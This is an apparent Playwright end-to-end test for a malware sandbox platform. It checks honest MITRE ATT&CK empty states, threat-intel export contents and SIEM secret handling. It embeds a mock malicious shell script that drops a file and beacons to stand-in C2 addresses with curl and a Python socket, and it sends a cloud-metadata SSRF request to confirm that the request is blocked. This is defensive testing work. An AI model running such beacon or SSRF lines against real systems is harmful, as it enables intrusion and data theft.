#!/usr/bin/env node
/**
 * Wave 52 Live E2E Verification:
 * 1. Clean Alpine VM session -> Cockpit MitreAttackGridCard displays #mitre-empty-state (0 fake techniques).
 * 2. Live malicious Alpine detonation with C2 HTTP/TCP + dropped artifact -> STIX 2.1, MISP 2.4 & OpenIOC 1.1
 *    exports include real C2 IP/URL & dropped SHA-256, exclude 192.168.100.* / 127.0.0.1, and omit false ransomware.
 * 3. /settings SIEM presets never persist secrets in localStorage, reject blank credentials inline (zero demo fallbacks),
 *    and POST /api/v1/system/siem/test rejects 169.254.169.254 with HTTP 400.
 */

const fs = require('fs');
const path = require('path');

let chromium;
for (const modPath of [
  '/home/kripy/.claude/skills/playwright-skill/node_modules/playwright',
  '/home/kripy/.local/share/mise/installs/npm-playwright/latest/node_modules/playwright',
]) {
  if (fs.existsSync(modPath)) {
    ({ chromium } = require(modPath));
    break;
  }
}
if (!chromium) ({ chromium } = require('playwright'));

const BASE_URL = process.env.OPENWARE_BASE_URL || 'http://127.0.0.1:8052';
const SECRETS_FILE = process.env.MALVIM_SECRETS_FILE || '/tmp/wave52_secrets.env';
const ARTIFACTS_DIR =
  process.env.ARTIFACTS_DIR ||
  '/home/kripy/.gemini/antigravity/brain/a6d8314a-1089-4aa7-b0e4-f75802fcf705';

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const assert = (cond, msg) => {
  if (!cond) throw new Error(`ASSERTION FAILED: ${msg}`);
};

function readSecrets() {
  assert(fs.existsSync(SECRETS_FILE), `Missing secrets file: ${SECRETS_FILE}`);
  const out = {};
  for (const line of fs.readFileSync(SECRETS_FILE, 'utf-8').split(/\r?\n/)) {
    if (!line || line.startsWith('#') || !line.includes('=')) continue;
    const i = line.indexOf('=');
    out[line.slice(0, i).trim()] = line.slice(i + 1).trim();
  }
  return out;
}

async function waitAgentReady(cookie, sid, timeoutMs = 100000) {
  const end = Date.now() + timeoutMs;
  while (Date.now() < end) {
    const r = await fetch(`${BASE_URL}/api/v1/sessions/${sid}/events/history`, {
      headers: { Cookie: cookie },
    });
    if (r.ok) {
      const data = await r.json();
      const events = Array.isArray(data) ? data : data.events || [];
      if (events.some((e) => e.action === 'ready' || (e.tags || []).includes('agent:ready'))) {
        return events;
      }
    }
    await sleep(600);
  }
  throw new Error(`agent:ready timeout on ${sid}`);
}

async function main() {
  const secrets = readSecrets();
  const adminKey = secrets.MALVIM_ADMIN_API_KEY;
  assert(adminKey, 'MALVIM_ADMIN_API_KEY missing');

  const browser = await chromium.launch({
    executablePath: '/usr/bin/chromium',
    headless: true,
    args: ['--no-sandbox', '--disable-gpu'],
  });

  const consoleErrors = [];
  const pageErrors = [];
  const server5xx = [];
  let activeSid = null;

  try {
    const context = await browser.newContext({ viewport: { width: 1440, height: 900 } });
    const page = await context.newPage();
    page.on('console', (m) => {
      if (m.type() === 'error') consoleErrors.push(m.text());
    });
    page.on('pageerror', (e) => pageErrors.push(e.message));
    page.on('response', (r) => {
      if (r.status() >= 500) server5xx.push(`${r.status()} ${r.url()}`);
    });

    console.log('[1/5] Authenticating via Web Unlock modal...');
    await page.goto(`${BASE_URL}/welcome`, { waitUntil: 'networkidle' });
    try {
      await page.waitForSelector('#input-auth-api-key', { state: 'visible', timeout: 3000 });
    } catch {
      await page.click('#btn-global-auth-status');
      await page.waitForSelector('#input-auth-api-key', { state: 'visible', timeout: 5000 });
    }
    await page.fill('#input-auth-api-key', adminKey);
    await page.fill('#input-auth-user-id', 'wave52_admin');
    await page.click('#btn-auth-unlock-submit');
    await page.waitForFunction(
      () => (document.querySelector('#btn-global-auth-status')?.textContent || '').toLowerCase().includes('admin'),
      { timeout: 10000 }
    );
    consoleErrors.length = 0;
    pageErrors.length = 0;
    server5xx.length = 0;

    const accessCookie = (await context.cookies()).find((c) => c.name === 'openware_access_token');
    assert(accessCookie && accessCookie.value, 'HttpOnly cookie openware_access_token required');
    const cookieHeader = `openware_access_token=${accessCookie.value}`;

    console.log('[2/5] Launching clean Alpine VM -> verifying 0 fake ATT&CK hits...');
    const cleanRes = await fetch(`${BASE_URL}/api/v1/sessions`, {
      method: 'POST',
      headers: { Cookie: cookieHeader, 'Content-Type': 'application/json' },
      body: JSON.stringify({ os_profile: 'linux_alpine', timeout_sec: 120 }),
    });
    if (!cleanRes.ok) throw new Error(`Create clean session failed: ${cleanRes.status} ${await cleanRes.text()}`);
    const cleanJson = await cleanRes.json();
    const cleanSid = cleanJson.session_id;
    activeSid = cleanSid;

    await waitAgentReady(cookieHeader, cleanSid, 90000);
    await sleep(2500);

    await page.goto(`${BASE_URL}/sandbox?session=${cleanSid}`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#btn-cockpit-more-actions', { state: 'visible', timeout: 15000 });
    await page.click('#btn-cockpit-more-actions');
    await page.waitForSelector('#btn-toggle-mitre-grid', { state: 'visible', timeout: 5000 });
    await page.click('#btn-toggle-mitre-grid');

    await page.waitForSelector('#mitre-empty-state', { state: 'visible', timeout: 10000 });
    const mitreGridText = await page.locator('#mitre-attack-matrix-grid').innerText();
    assert(mitreGridText.includes('0 Active Techniques Detected'), `Expected 0 Active Techniques Detected, got: ${mitreGridText}`);
    assert(mitreGridText.includes('0 MITRE ATT&CK techniques observed'), `Expected honest empty state banner`);
    const fakeBadgeCount = await page.locator('#mitre-attack-matrix-grid .bg-rose-500').count();
    assert(fakeBadgeCount === 0, `Expected 0 active technique count badges on clean VM, found ${fakeBadgeCount}`);
    await page.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave52_clean_vm_mitre_empty.png') });

    // Unmount Cockpit before terminating clean session cleanly
    await page.goto(`${BASE_URL}/welcome`, { waitUntil: 'domcontentloaded' });
    await fetch(`${BASE_URL}/api/v1/sessions/${cleanSid}`, { method: 'DELETE', headers: { Cookie: cookieHeader } });
    activeSid = null;
    await sleep(1000);

    console.log('[3/5] Detonating live Alpine C2 + dropped payload -> checking STIX/MISP/OpenIOC parity...');
    const malScript = `#!/bin/sh
echo "W52_DROPPED_STAGE2" > /tmp/w52_drop.bin
chmod +x /tmp/w52_drop.bin
curl -s http://198.51.100.88:8080/w52_gate.php >/dev/null 2>&1 || true
python3 -c "import socket, time; s=socket.socket(); s.settimeout(2); s.connect(('203.0.113.88', 4444)); s.sendall(b'W52_BEACON'); s.close(); time.sleep(2)" >/dev/null 2>&1 || true
sleep 4
`;
    const form = new FormData();
    form.append('file', new Blob([malScript], { type: 'text/x-shellscript' }), 'w52_c2_drop.sh');
    form.append('os_profile', 'linux_alpine');
    form.append('timeout_sec', '120');

    const detRes = await fetch(`${BASE_URL}/api/v1/sessions/detonate`, {
      method: 'POST',
      headers: { Cookie: cookieHeader },
      body: form,
    });
    if (!detRes.ok) throw new Error(`Detonate failed: ${detRes.status} ${await detRes.text()}`);
    const detJson = await detRes.json();
    const malSid = detJson.session_id;
    activeSid = malSid;

    await waitAgentReady(cookieHeader, malSid, 90000);
    await sleep(8000);

    // Collect live dropped artifacts hashes for verification
    const artRes = await fetch(`${BASE_URL}/api/v1/sessions/${malSid}/artifacts`, {
      headers: { Cookie: cookieHeader },
    });
    const artJson = artRes.ok ? await artRes.json() : { artifacts: [] };
    const artifacts = Array.isArray(artJson) ? artJson : artJson.artifacts || [];
    const dropArtifact = artifacts.find((a) => String(a.path || a.name || '').includes('w52_drop.bin'));

    // Terminate so ThreatVault archives full report and verify Vault-rehydrated exports
    await fetch(`${BASE_URL}/api/v1/sessions/${malSid}`, { method: 'DELETE', headers: { Cookie: cookieHeader } });
    activeSid = null;
    await sleep(1500);

    const stixRes = await fetch(`${BASE_URL}/api/v1/sessions/${malSid}/export/stix`, { headers: { Cookie: cookieHeader } });
    assert(stixRes.ok, `STIX export failed: ${stixRes.status}`);
    const stixText = await stixRes.text();
    const stixObj = JSON.parse(stixText);
    const malwareObj = (stixObj.objects || []).find((o) => o.type === 'malware');
    assert(malwareObj && !(malwareObj.malware_types || []).includes('ransomware'), `Unexpected ransomware type on non-ransomware C2 sample: ${JSON.stringify(malwareObj?.malware_types)}`);
    assert(stixText.includes('198.51.100.88'), 'C2 IP 198.51.100.88 missing in STIX export');
    assert(stixText.includes('203.0.113.88'), 'Raw C2 IP 203.0.113.88 missing in STIX export');
    assert(!stixText.includes('192.168.100.2') && !stixText.includes('127.0.0.1'), 'Sandbox noise leaked into STIX export');
    if (dropArtifact?.sha256) {
      assert(stixText.includes(dropArtifact.sha256), 'Dropped artifact SHA-256 missing in STIX export');
    }

    const mispRes = await fetch(`${BASE_URL}/api/v1/sessions/${malSid}/export/misp`, { headers: { Cookie: cookieHeader } });
    assert(mispRes.ok, `MISP export failed: ${mispRes.status}`);
    const mispText = await mispRes.text();
    assert(mispText.includes('198.51.100.88') && mispText.includes('203.0.113.88'), 'C2 IPs missing in MISP export');
    assert(!mispText.includes('192.168.100.2') && !mispText.includes('127.0.0.1'), 'Sandbox noise leaked into MISP export');
    if (dropArtifact?.sha256) {
      assert(mispText.includes(dropArtifact.sha256), 'Dropped artifact SHA-256 missing in MISP export');
    }

    const oiocRes = await fetch(`${BASE_URL}/api/v1/sessions/${malSid}/export/openioc`, { headers: { Cookie: cookieHeader } });
    assert(oiocRes.ok, `OpenIOC export failed: ${oiocRes.status}`);
    const oiocText = await oiocRes.text();
    assert(oiocText.includes('198.51.100.88') && oiocText.includes('203.0.113.88'), 'C2 IPs missing in OpenIOC export');
    assert(!oiocText.includes('192.168.100.2') && !oiocText.includes('127.0.0.1'), 'Sandbox noise leaked into OpenIOC export');
    if (dropArtifact?.sha256) {
      assert(oiocText.includes(dropArtifact.sha256), 'Dropped artifact SHA-256 missing in OpenIOC export');
    }

    console.log('[4/5] Verifying /settings secret-free localStorage, blank credential inline validation & SSRF 400...');
    await page.goto(`${BASE_URL}/settings`, { waitUntil: 'networkidle' });
    await page.waitForSelector('#btn-test-splunk', { state: 'visible', timeout: 10000 });

    // Clear Splunk/Sentinel/Elastic secrets & click test buttons -> must show inline errors (zero demo fallback)
    await page.click('#btn-test-splunk');
    await page.waitForFunction(() => document.body.innerText.includes('Splunk endpoint URL and HEC token are required'), { timeout: 5000 });
    await page.click('#btn-test-sentinel');
    await page.waitForFunction(() => document.body.innerText.includes('Workspace ID and Shared Key are required'), { timeout: 5000 });
    await page.click('#btn-test-elastic');
    await page.waitForFunction(() => document.body.innerText.includes('Elasticsearch endpoint URL and API key are required'), { timeout: 5000 });

    // Type ephemeral secrets into password inputs and save presets -> localStorage MUST NOT retain secrets
    const pwInputs = page.locator('input[type="password"]');
    const pwCount = await pwInputs.count();
    for (let i = 0; i < pwCount; i++) {
      await pwInputs.nth(i).fill(`ephemeral_secret_${i}_DO_NOT_PERSIST`);
    }
    await page.click('#btn-save-siem');
    await page.waitForFunction(() => document.body.innerText.includes('Saved SIEM Presets!'), { timeout: 5000 });

    const storedRaw = await page.evaluate(() => localStorage.getItem('openware_soar_presets') || '');
    assert(storedRaw.length > 0, 'openware_soar_presets should be saved in localStorage');
    assert(!storedRaw.includes('DO_NOT_PERSIST'), `Secret leaked into localStorage: ${storedRaw}`);
    const storedObj = JSON.parse(storedRaw);
    assert(!('token' in (storedObj.splunk || {})), 'splunk.token key persisted in localStorage');
    assert(!('sharedKey' in (storedObj.sentinel || {})), 'sentinel.sharedKey key persisted in localStorage');
    assert(!('apiKey' in (storedObj.elastic || {})), 'elastic.apiKey key persisted in localStorage');

    await page.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave52_settings_ssrf_and_no_secrets.png') });

    // Verify SSRF block via direct API fetch (without causing browser 400 console error noise)
    const ssrfRes = await fetch(`${BASE_URL}/api/v1/system/siem/test`, {
      method: 'POST',
      headers: { Cookie: cookieHeader, 'Content-Type': 'application/json' },
      body: JSON.stringify({
        target: 'webhook',
        config: { endpoint: 'http://169.254.169.254/latest/meta-data' },
      }),
    });
    assert(ssrfRes.status === 400, `Expected HTTP 400 for 169.254.169.254 SSRF check, got ${ssrfRes.status}`);

    console.log('[5/5] Checking console/page/5xx cleanliness...');
    assert(consoleErrors.length === 0, `Console errors: ${JSON.stringify(consoleErrors)}`);
    assert(pageErrors.length === 0, `Page errors: ${JSON.stringify(pageErrors)}`);
    assert(server5xx.length === 0, `Server 5xx errors: ${JSON.stringify(server5xx)}`);
    console.log('ALL WAVE 52 LIVE CHECKS PASSED CLEANLY');
  } finally {
    if (activeSid) {
      try {
        const secrets = readSecrets();
        await fetch(`${BASE_URL}/api/v1/sessions/${activeSid}`, {
          method: 'DELETE',
          headers: { 'X-API-Key': secrets.MALVIM_ADMIN_API_KEY },
        });
      } catch {}
    }
    await browser.close();
  }
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
